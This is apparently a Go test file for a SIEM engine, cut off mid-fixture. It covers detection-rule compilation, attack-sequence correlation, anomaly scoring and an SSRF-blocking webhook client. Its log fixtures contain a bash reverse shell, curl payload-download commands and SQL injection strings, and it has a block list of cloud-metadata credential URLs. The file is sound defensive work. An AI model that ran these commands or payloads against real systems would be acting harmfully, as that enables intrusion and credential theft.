package siem_test

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"io"
	"math"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/phr3nzy/siembox/internal/config"
	"github.com/phr3nzy/siembox/internal/model"
	"github.com/phr3nzy/siembox/internal/siem"
	"github.com/phr3nzy/siembox/internal/store/meta"
)

func openTestEngine(t *testing.T, allowPrivateWebhooks bool, maxGroupKeys int) (*siem.Engine, *meta.Store, *siem.WebhookDispatcher) {
	t.Helper()
	dbPath := filepath.Join(t.TempDir(), "meta.db")
	st, err := meta.Open(dbPath)
	if err != nil {
		t.Fatalf("meta.Open: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })

	cfg := config.Default()
	cfg.AllowPrivateWebhooks = allowPrivateWebhooks
	if maxGroupKeys > 0 {
		cfg.RuleMaxGroupKeys = maxGroupKeys
	}
	wh := siem.NewSafeWebhookClient(allowPrivateWebhooks, 3*time.Second)
	eng, err := siem.NewEngine(st, cfg, wh)
	if err != nil {
		t.Fatalf("siem.NewEngine: %v", err)
	}
	return eng, st, wh
}

func TestSigmaCompilerModifiersAndBooleanAST(t *testing.T) {
	ruleYAML := []byte(`
title: Complex Auth and Exploit Sigma AST
id: test-sigma-ast-001
status: stable
level: high
tags:
  - attack.initial_access
  - attack.credential_access
  - attack.t1190
  - attack.t1110.001
logsource:
  product: linux
  service: auth
  signal: logs
detection:
  sel_auth:
    service|startswith: auth
    body|contains|all:
      - Failed password
      - invalid user
    attrs.attempts|gte: 3
    attrs.latency_ms|lt: 500
  filter_local:
    src_ip|cidr:
      - 127.0.0.0/8
      - 10.0.0.0/8
      - ::1/128
  sel_exploit_sqli:
    http.target|endswith: .php
    body|re: "(?i)(union\\s+select|'\\s*or\\s+1=1)"
  sel_exploit_rce:
    attrs.score|gt: 90
    attrs.rank|lte: 5
    process.command_line|contains: /dev/tcp/
  condition: (sel_auth and not filter_local) or 1 of sel_exploit_*
`)

	compiled, err := siem.CompileRule(ruleYAML)
	if err != nil {
		t.Fatalf("CompileRule failed: %v", err)
	}
	if compiled.ID != "test-sigma-ast-001" || compiled.Level != "high" {
		t.Fatalf("unexpected compiled metadata: id=%q level=%q", compiled.ID, compiled.Level)
	}
	if len(compiled.MITRETactics) != 2 || len(compiled.MITRETechniques) != 2 {
		t.Fatalf("unexpected MITRE tags: tactics=%v techniques=%v", compiled.MITRETactics, compiled.MITRETechniques)
	}

	// 1. External auth failure -> matches (sel_auth and not filter_local)
	extAuth := model.LogRecord{
		TenantID:  "t1",
		Seq:       1,
		Timestamp: time.Now().UnixNano(),
		Service:   "auth-api",
		Body:      "sshd: Failed password for invalid user deploy",
		Attrs: map[string]string{
			"src_ip":     "198.51.100.42",
			"attempts":   "3",
			"latency_ms": "120",
		},
	}
	if !compiled.MatchLog(extAuth) {
		t.Fatalf("expected external auth log to match")
	}

	// 2. Internal RFC1918 auth failure -> blocked by `not filter_local`
	localAuth := extAuth
	localAuth.Attrs = map[string]string{
		"src_ip":     "10.24.1.9",
		"attempts":   "5",
		"latency_ms": "50",
	}
	if compiled.MatchLog(localAuth) {
		t.Fatalf("expected RFC1918 auth log to be excluded by filter_local")
	}

	// 3. Exploit SQLi branch -> matches `1 of sel_exploit_*` even if from 10.x
	sqliLog := model.LogRecord{
		TenantID:  "t1",
		Seq:       3,
		Timestamp: time.Now().UnixNano(),
		Service:   "web",
		Body:      "GET /login.php?id=1' OR 1=1--",
		Attrs: map[string]string{
			"src_ip":      "10.0.0.5",
			"http.target": "/admin/login.php",
		},
	}
	if !compiled.MatchLog(sqliLog) {
		t.Fatalf("expected sel_exploit_sqli branch to match")
	}

	// 4. Exploit RCE branch -> matches `1 of sel_exploit_*` via gt/lte/contains
	rceLog := model.LogRecord{
		TenantID:  "t1",
		Seq:       4,
		Timestamp: time.Now().UnixNano(),
		Service:   "worker",
		Body:      "spawned shell",
		Attrs: map[string]string{
			"score":                "95.5",
			"rank":                 "5",
			"process.command_line": "bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'",
		},
	}
	if !compiled.MatchLog(rceLog) {
		t.Fatalf("expected sel_exploit_rce branch to match")
	}

	// 5. All-of quantifier test
	allOfYAML := []byte(`
title: All Of Quantifier Check
id: test-all-of
level: medium
detection:
  sel_a:
    service: api
  sel_b:
    severity: ERROR
  condition: all of them
`)
	allRule, err := siem.CompileRule(allOfYAML)
	if err != nil {
		t.Fatalf("CompileRule all of them: %v", err)
	}
	if allRule.MatchLog(model.LogRecord{Service: "api", Severity: "INFO"}) {
		t.Fatalf("expected all of them to reject partial match")
	}
	if !allRule.MatchLog(model.LogRecord{Service: "api", Severity: "ERROR"}) {
		t.Fatalf("expected all of them to accept full match")
	}

	// 6. Malformed condition / unknown selection / bad regex / bad CIDR -> compile errors
	badRules := []string{
		`title: Bad Ref
id: bad-1
detection:
  sel_a:
    service: api
  condition: sel_a and unknown_sel`,
		`title: Bad Regex
id: bad-2
detection:
  sel_a:
    body|re: "[unclosed"
  condition: sel_a`,
		`title: Bad CIDR
id: bad-3
detection:
  sel_a:
    src_ip|cidr: "999.999.1.1/99"
  condition: sel_a`,
	}
	for i, raw := range badRules {
		if _, err := siem.CompileRule([]byte(raw)); err == nil {
			t.Fatalf("bad rule #%d expected error, got nil", i)
		}
	}
}

func TestCrossSignalSpanToLogSequence(t *testing.T) {
	ctx := context.Background()
	eng, _, _ := openTestEngine(t, false, 50000)

	seqYAML := []byte(`
title: HTTP 500 SQL Error Span Followed By Shell Egress Log
id: test-cross-seq-001
level: critical
tags:
  - attack.initial_access
  - attack.execution
  - attack.t1190
  - attack.t1059.004
detection:
  step_http_sqli:
    status_code: ERROR
    http.status_code|gte: 500
    db.error|contains: syntax error
  step_shell_egress:
    body|contains: /bin/sh
  condition: step_http_sqli or step_shell_egress
correlation:
  type: sequence
  group_by:
    - trace_id
  window: 2m
  steps:
    - name: sqli_500_span
      signal: spans
      selection: step_http_sqli
    - name: child_shell_log
      signal: logs
      selection: step_shell_egress
`)

	if _, err := eng.UpsertTenantRule(ctx, "tenant-a", seqYAML, true); err != nil {
		t.Fatalf("UpsertTenantRule: %v", err)
	}

	baseTS := time.Date(2026, 11, 29, 6, 0, 0, 0, time.UTC).UnixNano()

	// Case 1: Out-of-order (Log BEFORE Span on trace-out-of-order) -> MUST NOT fire
	sigs, err := eng.ProcessLogs(ctx, "tenant-a", []model.LogRecord{{
		TenantID:  "tenant-a",
		Seq:       10,
		Timestamp: baseTS,
		TraceID:   "trace-out-of-order",
		Service:   "api-gateway",
		Host:      "prod-web-01",
		Body:      "execve /bin/sh -c curl http://198.51.100.8/p.sh",
	}})
	if err != nil {
		t.Fatalf("ProcessLogs out-of-order: %v", err)
	}
	if len(sigs) != 0 {
		t.Fatalf("expected 0 signals on step 2 without step 1, got %d", len(sigs))
	}
	sigs, err = eng.ProcessSpans(ctx, "tenant-a", []model.SpanRecord{{
		TenantID:   "tenant-a",
		Seq:        11,
		Timestamp:  baseTS + int64(5*time.Second),
		TraceID:    "trace-out-of-order",
		SpanID:     "span-1",
		Service:    "api-gateway",
		Operation:  "POST /api/orders",
		StatusCode: "ERROR",
		Host:       "prod-web-01",
		Attrs: map[string]string{
			"http.status_code": "500",
			"db.error":         "pq: syntax error at or near \"UNION\"",
		},
	}})
	if err != nil {
		t.Fatalf("ProcessSpans out-of-order: %v", err)
	}
	if len(sigs) != 0 {
		t.Fatalf("expected 0 signals when span follows log out-of-order, got %d", len(sigs))
	}

	// Case 2: Expired window (>2m between Span and Log on trace-expired) -> MUST NOT fire
	_, err = eng.ProcessSpans(ctx, "tenant-a", []model.SpanRecord{{
		TenantID:   "tenant-a",
		Seq:        20,
		Timestamp:  baseTS,
		TraceID:    "trace-expired",
		SpanID:     "span-2",
		Service:    "api-gateway",
		Operation:  "POST /api/orders",
		StatusCode: "ERROR",
		Host:       "prod-web-01",
		Attrs: map[string]string{
			"http.status_code": "500",
			"db.error":         "pq: syntax error at or near \"'\"",
		},
	}})
	if err != nil {
		t.Fatalf("ProcessSpans expired: %v", err)
	}
	sigs, err = eng.ProcessLogs(ctx, "tenant-a", []model.LogRecord{{
		TenantID:  "tenant-a",
		Seq:       21,
		Timestamp: baseTS + int64(2*time.Minute+5*time.Second),
		TraceID:   "trace-expired",
		Service:   "api-gateway",
		Host:      "prod-web-01",
		Body:      "spawned /bin/sh -c id",
	}})
	if err != nil {
		t.Fatalf("ProcessLogs expired: %v", err)
	}
	if len(sigs) != 0 {
		t.Fatalf("expected 0 signals after 2m window expiry, got %d", len(sigs))
	}

	// Case 3: Cross-tenant isolation (Span in tenant-a, Log in tenant-b with same trace_id!) -> MUST NOT fire
	_, err = eng.UpsertTenantRule(ctx, "tenant-b", seqYAML, true)
	if err != nil {
		t.Fatalf("UpsertTenantRule tenant-b: %v", err)
	}
	_, _ = eng.ProcessSpans(ctx, "tenant-a", []model.SpanRecord{{
		TenantID:   "tenant-a",
		Seq:        30,
		Timestamp:  baseTS,
		TraceID:    "trace-shared-id",
		SpanID:     "span-3",
		Service:    "api-gateway",
		StatusCode: "ERROR",
		Attrs: map[string]string{
			"http.status_code": "500",
			"db.error":         "syntax error near SELECT",
		},
	}})
	sigs, err = eng.ProcessLogs(ctx, "tenant-b", []model.LogRecord{{
		TenantID:  "tenant-b",
		Seq:       31,
		Timestamp: baseTS + int64(10*time.Second),
		TraceID:   "trace-shared-id",
		Service:   "api-gateway",
		Body:      "exec /bin/sh",
	}})
	if err != nil || len(sigs) != 0 {
		t.Fatalf("expected strict tenant isolation on sequence state, got sigs=%v err=%v", sigs, err)
	}

	// Case 4: Valid in-order Span -> Log within 2m on same trace_id -> MUST FIRE!
	_, err = eng.ProcessSpans(ctx, "tenant-a", []model.SpanRecord{{
		TenantID:   "tenant-a",
		Seq:        40,
		Timestamp:  baseTS + int64(3*time.Minute),
		TraceID:    "trace-attack-valid",
		SpanID:     "span-40",
		Service:    "api-gateway",
		Operation:  "GET /api/search",
		StatusCode: "ERROR",
		Host:       "prod-web-02",
		Attrs: map[string]string{
			"http.status_code": "500",
			"db.error":         "SQLITE_ERROR: syntax error",
			"src_ip":           "203.0.113.77",
		},
	}})
	if err != nil {
		t.Fatalf("ProcessSpans valid: %v", err)
	}

	sigs, err = eng.ProcessLogs(ctx, "tenant-a", []model.LogRecord{{
		TenantID:  "tenant-a",
		Seq:       41,
		Timestamp: baseTS + int64(3*time.Minute+25*time.Second),
		TraceID:   "trace-attack-valid",
		Service:   "api-gateway",
		Host:      "prod-web-02",
		Body:      "child process /bin/sh -c 'curl -s http://203.0.113.77/stage2'",
	}})
	if err != nil {
		t.Fatalf("ProcessLogs valid: %v", err)
	}
	if len(sigs) != 1 {
		t.Fatalf("expected 1 cross-signal sequence SecuritySignal, got %d", len(sigs))
	}
	sig := sigs[0]
	if sig.RuleID != "test-cross-seq-001" || sig.Severity != "critical" {
		t.Fatalf("unexpected signal: %+v", sig)
	}
	if len(sig.MatchedTraceIDs) == 0 || sig.MatchedTraceIDs[0] != "trace-attack-valid" {
		t.Fatalf("expected MatchedTraceIDs to contain trace-attack-valid, got %v", sig.MatchedTraceIDs)
	}
	if len(sig.MatchedLogSeqs) == 0 || sig.MatchedLogSeqs[0] != 41 {
		t.Fatalf("expected MatchedLogSeqs to contain 41, got %v", sig.MatchedLogSeqs)
	}
}

func TestCorrelationLRUCap50000Spray(t *testing.T) {
	ctx := context.Background()
	const maxKeys = 50000
	eng, _, _ := openTestEngine(t, false, maxKeys)

	threshYAML := []byte(`
title: Spray Threshold Rule
id: test-lru-threshold
level: medium
detection:
  sel:
    body: auth_fail
  condition: sel
correlation:
  type: threshold
  group_by: [src_ip]
  window: 10m
  count: 5
`)
	seqYAML := []byte(`
title: Spray Sequence Rule
id: test-lru-sequence
level: high
detection:
  s1:
    body: auth_fail
  s2:
    body: auth_ok
  condition: s1 or s2
correlation:
  type: sequence
  group_by: [src_ip]
  window: 10m
  steps:
    - signal: logs
      selection: s1
    - signal: logs
      selection: s2
`)

	if _, err := eng.UpsertTenantRule(ctx, "tenant-spray", threshYAML, true); err != nil {
		t.Fatalf("UpsertTenantRule threshold: %v", err)
	}
	if _, err := eng.UpsertTenantRule(ctx, "tenant-spray", seqYAML, true); err != nil {
		t.Fatalf("UpsertTenantRule sequence: %v", err)
	}

	baseTS := time.Now().UnixNano()
	const totalUniqueIPs = 60000
	const batchSize = 2000

	for start := 0; start < totalUniqueIPs; start += batchSize {
		batch := make([]model.LogRecord, 0, batchSize)
		for i := start; i < start+batchSize; i++ {
			ip := fmt.Sprintf("198.%d.%d.%d", (i>>16)&0xff, (i>>8)&0xff, i&0xff)
			batch = append(batch, model.LogRecord{
				TenantID:  "tenant-spray",
				Seq:       uint64(i + 1),
				Timestamp: baseTS + int64(i)*int64(time.Millisecond),
				Service:   "sshd",
				Body:      "auth_fail",
				Attrs:     map[string]string{"src_ip": ip},
			})
		}
		if _, err := eng.ProcessLogs(ctx, "tenant-spray", batch); err != nil {
			t.Fatalf("ProcessLogs batch %d: %v", start, err)
		}

		threshActive := eng.ActiveGroupKeys("tenant-spray", "test-lru-threshold")
		seqActive := eng.ActiveGroupKeys("tenant-spray", "test-lru-sequence")
		if threshActive > maxKeys {
			t.Fatalf("threshold active keys %d exceeded RuleMaxGroupKeys %d", threshActive, maxKeys)
		}
		if seqActive > maxKeys {
			t.Fatalf("sequence active keys %d exceeded RuleMaxGroupKeys %d", seqActive, maxKeys)
		}
	}

	if got := eng.ActiveGroupKeys("tenant-spray", "test-lru-threshold"); got != maxKeys {
		t.Fatalf("expected threshold LRU size == %d after 60k spray, got %d", maxKeys, got)
	}
	if got := eng.ActiveGroupKeys("tenant-spray", "test-lru-sequence"); got != maxKeys {
		t.Fatalf("expected sequence LRU size == %d after 60k spray, got %d", maxKeys, got)
	}

	// Oldest key (index 0) must have been evicted, so sending step 2 for IP #0 must NOT complete sequence;
	// newest key (index 59999) is still resident, so sending step 2 for IP #59999 MUST fire!
	ipOldest := "198.0.0.0"
	ipNewest := fmt.Sprintf("198.%d.%d.%d", (59999>>16)&0xff, (59999>>8)&0xff, 59999&0xff)

	sigsOld, err := eng.ProcessLogs(ctx, "tenant-spray", []model.LogRecord{{
		TenantID:  "tenant-spray",
		Seq:       70001,
		Timestamp: baseTS + int64(2*time.Minute),
		Service:   "sshd",
		Body:      "auth_ok",
		Attrs:     map[string]string{"src_ip": ipOldest},
	}})
	if err != nil || len(sigsOld) != 0 {
		t.Fatalf("expected evicted oldest IP not to fire sequence, got sigs=%v err=%v", sigsOld, err)
	}

	sigsNew, err := eng.ProcessLogs(ctx, "tenant-spray", []model.LogRecord{{
		TenantID:  "tenant-spray",
		Seq:       70002,
		Timestamp: baseTS + int64(2*time.Minute),
		Service:   "sshd",
		Body:      "auth_ok",
		Attrs:     map[string]string{"src_ip": ipNewest},
	}})
	if err != nil || len(sigsNew) != 1 {
		t.Fatalf("expected resident newest IP to fire sequence, got sigs=%v err=%v", sigsNew, err)
	}
}

func TestFirstSeenAnomalyCheckpointsRiskCasesReplayAndMITRE(t *testing.T) {
	ctx := context.Background()
	eng, st, _ := openTestEngine(t, false, 50000)

	t0 := time.Date(2026, 11, 29, 0, 0, 0, 0, time.UTC)
	nowVal := t0
	eng.SetClock(func() time.Time { return nowVal })

	firstSeenYAML := []byte(`
title: Privileged First Seen IP
id: test-first-seen
level: high
tags:
  - attack.initial_access
  - attack.t1078
detection:
  sel:
    user.name: root
    event: login_ok
  condition: sel
correlation:
  type: first_seen
  entity_field: user.name
  value_field: src_ip
  warmup_events: 5
`)
	anomalyYAML := []byte(`
title: Egress Bytes Z-Score Anomaly
id: test-anomaly
level: critical
tags:
  - attack.exfiltration
  - attack.t1041
detection:
  sel:
    direction: outbound
  condition: sel
correlation:
  type: anomaly
  group_by: [service]
  metric_field: bytes_out
  z_score: 3.5
  min_samples: 20
`)

	if _, err := eng.UpsertTenantRule(ctx, "t1", firstSeenYAML, true); err != nil {
		t.Fatalf("UpsertTenantRule first_seen: %v", err)
	}
	if _, err := eng.UpsertTenantRule(ctx, "t1", anomalyYAML, true); err != nil {
		t.Fatalf("UpsertTenantRule anomaly: %v", err)
	}

	// Warmup 5 events for root from 203.0.113.1..2 -> zero alerts
	for i := 0; i < 5; i++ {
		ip := "203.0.113.1"
		if i%2 == 1 {
			ip = "203.0.113.2"
		}
		sigs, err := eng.ProcessLogs(ctx, "t1", []model.LogRecord{{
			TenantID:  "t1",
			Seq:       uint64(i + 1),
			Timestamp: t0.Add(time.Duration(i) * time.Minute).UnixNano(),
			Service:   "sshd",
			Host:      "bastion-01",
			Body:      "Accepted publickey",
			Attrs:     map[string]string{"user.name": "root", "src_ip": ip, "event": "login_ok"},
		}})
		if err != nil || len(sigs) != 0 {
			t.Fatalf("warmup event %d unexpectedly fired: sigs=%v err=%v", i, sigs, err)
		}
	}

	// Checkpoint & restore into a brand new Engine instance!
	if err := eng.Checkpoint(ctx, "t1"); err != nil {
		t.Fatalf("Checkpoint: %v", err)
	}

	eng2, err := siem.NewEngine(st, config.Default(), nil)
	if err != nil {
		t.Fatalf("NewEngine 2: %v", err)
	}
	eng2.SetClock(func() time.Time { return nowVal })
	if err := eng2.RestoreCheckpoints(ctx, "t1"); err != nil {
		t.Fatalf("RestoreCheckpoints: %v", err)
	}

	// Known IP after restore -> still zero alerts
	sigs, err := eng2.ProcessLogs(ctx, "t1", []model.LogRecord{{
		TenantID:  "t1",
		Seq:       6,
		Timestamp: t0.Add(6 * time.Minute).UnixNano(),
		Service:   "sshd",
		Body:      "Accepted publickey",
		Attrs:     map[string]string{"user.name": "root", "src_ip": "203.0.113.1", "event": "login_ok"},
	}})
	if err != nil || len(sigs) != 0 {
		t.Fatalf("known IP after checkpoint restore fired: sigs=%v err=%v", sigs, err)
	}

	// Novel IP after warmup -> FIRES high signal (+50 risk to user "root")!
	nowVal = t0.Add(10 * time.Minute)
	sigsFS, err := eng2.ProcessLogs(ctx, "t1", []model.LogRecord{{
		TenantID:  "t1",
		Seq:       7,
		Timestamp: nowVal.UnixNano(),
		TraceID:   "trace-root-novel",
		Service:   "sshd",
		Body:      "Accepted publickey",
		Attrs:     map[string]string{"user.name": "root", "src_ip": "198.51.100.250", "event": "login_ok"},
	}})
	if err != nil || len(sigsFS) != 1 {
		t.Fatalf("expected novel IP to fire first_seen after restore, got sigs=%v err=%v", sigsFS, err)
	}

	// Check EntityRisk immediately: high == 50
	risks, err := eng2.TopRiskyEntities(ctx, "t1", 10)
	if err != nil || len(risks) == 0 {
		t.Fatalf("TopRiskyEntities failed: risks=%v err=%v", risks, err)
	}
	if math.Abs(risks[0].Score-50.0) > 0.1 {
		t.Fatalf("expected initial high signal risk score ~50.0, got %.2f", risks[0].Score)
	}

	// Advance clock by 24h -> exponential half-life decay should halve score to 25.0!
	nowVal = nowVal.Add(24 * time.Hour)
	risksAfter24h, err := eng2.TopRiskyEntities(ctx, "t1", 10)
	if err != nil || len(risksAfter24h) == 0 {
		t.Fatalf("TopRiskyEntities after 24h failed: %v", err)
	}
	if math.Abs(risksAfter24h[0].Score-25.0) > 0.2 {
		t.Fatalf("expected 24h half-life decayed score ~25.0, got %.2f", risksAfter24h[0].Score)
	}

	// Feed 20 baseline egress logs (~1000..1190 bytes) + 1 massive 50 MB spike -> anomaly FIRES!
	var anomBatch []model.LogRecord
	for i := 0; i < 20; i++ {
		anomBatch = append(anomBatch, model.LogRecord{
			TenantID:  "t1",
			Seq:       uint64(100 + i),
			Timestamp: nowVal.Add(time.Duration(i) * time.Second).UnixNano(),
			Service:   "payments-api",
			Body:      "egress flow",
			Attrs: map[string]string{
				"direction": "outbound",
				"bytes_out": fmt.Sprintf("%d", 1000+(i%5)*40),
			},
		})
	}
	if s, err := eng2.ProcessLogs(ctx, "t1", anomBatch); err != nil || len(s) != 0 {
		t.Fatalf("expected 0 anomaly signals during 20-sample baseline, got %v (err=%v)", s, err)
	}

	sigsAnom, err := eng2.ProcessLogs(ctx, "t1", []model.LogRecord{{
		TenantID:  "t1",
		Seq:       150,
		Timestamp: nowVal.Add(30 * time.Second).UnixNano(),
		TraceID:   "trace-exfil-99",
		Service:   "payments-api",
		Body:      "egress spike",
		Attrs: map[string]string{
			"direction": "outbound",
			"bytes_out": "52428800",
		},
	}})
	if err != nil || len(sigsAnom) != 1 {
		t.Fatalf("expected 1 anomaly signal on 50MB spike, got %v (err=%v)", sigsAnom, err)
	}

	// MITRE coverage check
	matrix, err := eng2.MITREMatrix(ctx, "t1")
	if err != nil {
		t.Fatalf("MITREMatrix: %v", err)
	}
	if matrix.CoveredTechniques < 2 || matrix.TotalSignalCount < 2 {
		t.Fatalf("expected MITRE matrix to reflect active rules and signals, got %+v", matrix)
	}

	// Case creation linking both signals, log seqs, and trace IDs + comments + signal status update
	createdCase, err := eng2.CreateCaseFromSignals(
		ctx,
		"t1",
		"Root Novel Login & Egress Exfiltration",
		"Investigating correlated privileged login and outbound spike",
		[]string{sigsFS[0].ID, sigsAnom[0].ID},
		[]string{"198.51.100.250"},
	)
	if err != nil {
		t.Fatalf("CreateCaseFromSignals: %v", err)
	}
	if createdCase.Severity != "critical" {
		t.Fatalf("expected case severity promoted to critical, got %q", createdCase.Severity)
	}
	if len(createdCase.TraceIDs) != 2 || len(createdCase.LogSeqs) != 2 {
		t.Fatalf("expected case to link 2 trace IDs and 2 log seqs, got traces=%v seqs=%v", createdCase.TraceIDs, createdCase.LogSeqs)
	}

	cmt, err := eng2.AddCaseComment(ctx, "t1", createdCase.ID, "analyst@siembox.io", "Isolated bastion-01 and rotated keys")
	if err != nil || cmt.ID == "" {
		t.Fatalf("AddCaseComment: cmt=%+v err=%v", cmt, err)
	}
	if err := eng2.UpdateSignalStatus(ctx, "t1", sigsFS[0].ID, model.SignalStatusBenign); err != nil {
		t.Fatalf("UpdateSignalStatus: %v", err)
	}

	// Replay sandbox check (must NOT persist alerts to live tenant signals!)
	beforeSignals, err := st.ListSignals(ctx, "t1", model.SignalFilter{})
	if err != nil {
		t.Fatalf("ListSignals: %v", err)
	}
	replayRes, err := eng2.Replay(ctx, firstSeenYAML, []model.LogRecord{
		{Seq: 1, Timestamp: 1000, Attrs: map[string]string{"user.name": "root", "src_ip": "1.1.1.1", "event": "login_ok"}},
		{Seq: 2, Timestamp: 2000, Attrs: map[string]string{"user.name": "root", "src_ip": "1.1.1.1", "event": "login_ok"}},
		{Seq: 3, Timestamp: 3000, Attrs: map[string]string{"user.name": "root", "src_ip": "1.1.1.1", "event": "login_ok"}},
		{Seq: 4, Timestamp: 4000, Attrs: map[string]string{"user.name": "root", "src_ip": "1.1.1.1", "event": "login_ok"}},
		{Seq: 5, Timestamp: 5000, Attrs: map[string]string{"user.name": "root", "src_ip": "1.1.1.1", "event": "login_ok"}},
		{Seq: 6, Timestamp: 6000, Attrs: map[string]string{"user.name": "root", "src_ip": "8.8.8.8", "event": "login_ok"}},
	}, nil)
	if err != nil {
		t.Fatalf("Replay: %v", err)
	}
	if !replayRes.Valid || replayRes.MatchedCount != 1 || len(replayRes.Signals) != 1 {
		t.Fatalf("unexpected ReplayResult: %+v", replayRes)
	}
	afterSignals, _ := st.ListSignals(ctx, "t1", model.SignalFilter{})
	if len(afterSignals) != len(beforeSignals) {
		t.Fatalf("Replay leaked signals into live SQLite store: before=%d after=%d", len(beforeSignals), len(afterSignals))
	}
}

func TestSafeWebhookSSRFAndHMACSignature(t *testing.T) {
	ctx := context.Background()

	var receivedBody []byte
	var receivedSig string
	var hits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		receivedSig = r.Header.Get("X-Siembox-Signature")
		b, _ := io.ReadAll(r.Body)
		receivedBody = b
		w.WriteHeader(http.StatusAccepted)
	}))
	defer srv.Close()

	// 1. Default strict mode (allowPrivate == false) MUST block loopback, IMDS link-local, RFC1918, CGNAT, IPv6 ::1 & ULA, and DNS-rebinding hostnames!
	strictClient := siem.NewSafeWebhookClient(false, 2*time.Second)
	blockedTargets := []string{
		srv.URL, // http://127.0.0.1:<port>
		"http://127.0.0.1:8080/hook",
		"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
		"http://[::1]:8080/hook",
		"http://[::ffff:169.254.169.254]/latest/meta-data/",
		"http://10.0.0.12:8080/hook",
		"http://172.16.5.4:8080/hook",
		"http://192.168.1.1:8080/hook",
		"http://100.64.10.20:8080/hook",
		"http://[fd00::1]:8080/hook",
	}
	for _, target := range blockedTargets {
		err := strictClient.Send(ctx, target, "topsecret", map[string]string{"ping": "ssrf"})
		if err == nil {
			t.Fatalf("expected strict webhook client to block private/loopback target %q, but succeeded!", target)
		}
	}
	if hits.Load() != 0 {
		t.Fatalf("strict webhook client actually connected to local httptest server (%d hits)!", hits.Load())
	}

	// 2. AllowPrivateWebhooks == true override for test delivery -> verifies HMAC-SHA256 header!
	allowClient := siem.NewSafeWebhookClient(true, 2*time.Second)
	secret := "whsec_siembox_test_key"
	payload := model.SecuritySignal{
		ID:        "sig-123",
		TenantID:  "tenant-a",
		RuleID:    "rule-ssh",
		RuleTitle: "SSH Brute Force",
		Severity:  "high",
	}
	if err := allowClient.Send(ctx, srv.URL, secret, payload); err != nil {
		t.Fatalf("expected allowPrivate=true client to deliver to httptest server: %v", err)
	}
	if hits.Load() != 1 {
		t.Fatalf("expected 1 webhook delivery, got %d", hits.Load())
	}

	mac := hmac.New(sha256.New, []byte(secret))
	mac.Write(receivedBody)
	expectedSig := "sha256=" + hex.EncodeToString(mac.Sum(nil))
	if receivedSig != expectedSig {
		t.Fatalf("HMAC signature mismatch: got %q, want %q", receivedSig, expectedSig)
	}
	if !siem.VerifyWebhookSignature(secret, receivedBody, receivedSig) {
		t.Fatalf("VerifyWebhookSignature returned false on valid signature")
	}

	// 3. DNS-rebinding defense: hostname resolving to private/metadata IP (or mixed public+loopback)
	// must be blocked inside DialContext, and valid public hostname must dial the pinned IP literal once.
	rebindClient := siem.NewSafeWebhookClientWithResolver(false, 2*time.Second, func(ctx context.Context, host string) ([]string, error) {
		switch host {
		case "metadata.evil.example":
			return []string{"169.254.169.254"}, nil
		case "dualstack.evil.example":
			return []string{"93.184.216.34", "127.0.0.1"}, nil
		default:
			return nil, fmt.Errorf("unexpected host %q", host)
		}
	})
	if err := rebindClient.Send(ctx, "http://metadata.evil.example/hook", secret, payload); err == nil {
		t.Fatalf("expected DNS-rebinding hostname resolving to 169.254.169.254 to be blocked")
	}
	if err := rebindClient.Send(ctx, "http://dualstack.evil.example/hook", secret, payload); err == nil {
		t.Fatalf("expected dual-stack hostname containing 127.0.0.1 to be blocked")
	}
}

func TestBuiltin20RulesPositiveAndBenignFixtures(t *testing.T) {
	ctx := context.Background()
	eng, _, _ := openTestEngine(t, false, 50000)
	if err := eng.LoadBuiltinRules(); err != nil {
		t.Fatalf("LoadBuiltinRules: %v", err)
	}

	rules, err := eng.ListRules(ctx, "tenant-builtin")
	if err != nil {
		t.Fatalf("ListRules: %v", err)
	}
	if len(rules) != 40 {
		t.Fatalf("expected exactly 40 built-in rules, got %d", len(rules))
	}

	seenIDs := make(map[string]bool)
	for _, r := range rules {
		if !r.Builtin || !r.Enabled {
			t.Fatalf("expected builtin enabled rule, got %+v", r)
		}
		if len(r.MITRETactics) == 0 || len(r.MITRETechniques) == 0 {
			t.Fatalf("builtin rule %s (%s) missing MITRE tactics/techniques", r.ID, r.Title)
		}
		if seenIDs[r.ID] {
			t.Fatalf("duplicate builtin rule ID %q", r.ID)
		}
		seenIDs[r.ID] = true
	}

	// Verify ZERO false positives across realistic benign microservice, cloud, WAF, DB, and cache logs/spans!
	benignLogs := []model.LogRecord{
		{TenantID: "tenant-benign", Seq: 1, Timestamp: 1_700_000_000_000_000_000, Service: "api-gateway", Host: "web-1", Severity: "INFO", Body: "GET /healthz 200 OK", Attrs: map[string]string{"http.status_code": "200", "src_ip": "198.51.100.10"}},
		{TenantID: "tenant-benign", Seq: 2, Timestamp: 1_700_000_001_000_000_000, Service: "sshd", Host: "bastion-1", Severity: "INFO", Body: "Accepted publickey for deploy from 198.51.100.11 port 51234 ssh2", Attrs: map[string]string{"user.name": "deploy", "src_ip": "198.51.100.11"}},
		{TenantID: "tenant-benign", Seq: 3, Timestamp: 1_700_000_002_000_000_000, Service: "coredns", Host: "dns-1", Severity: "INFO", Body: "A? api.siembox.com. NOERROR", Attrs: map[string]string{"dns.question.name": "api.siembox.com"}},
		{TenantID: "tenant-benign", Seq: 4, Timestamp: 1_700_000_003_000_000_000, Service: "worker", Host: "worker-1", Severity: "INFO", Body: "processed job batch=42", Attrs: map[string]string{"bytes_out": "2048", "direction": "outbound"}},
		{TenantID: "tenant-benign", Seq: 5, Timestamp: 1_700_000_004_000_000_000, Service: "kube-apiserver", Host: "k8s-cp-1", Severity: "INFO", Body: "audit verb=get resource=pods", Attrs: map[string]string{"k8s.resource": "pods", "k8s.verb": "get", "user.name": "system:serviceaccount:default:app"}},
		{TenantID: "tenant-benign", Seq: 6, Timestamp: 1_700_000_005_000_000_000, Service: "aws-waf", Host: "alb-1", Severity: "INFO", Body: "AWS WAF ALLOW POST /v1/orders", Attrs: map[string]string{"aws.waf.action": "ALLOW", "http.target": "/v1/orders", "src_ip": "198.51.100.12"}},
		{TenantID: "tenant-benign", Seq: 7, Timestamp: 1_700_000_006_000_000_000, Service: "checkout-api", Host: "ecs-1", Severity: "INFO", Body: "NestJS request completed", Attrs: map[string]string{"nestjs.context": "OrdersController", "ecs.stop_code": "ServiceSchedulerInitiated"}},
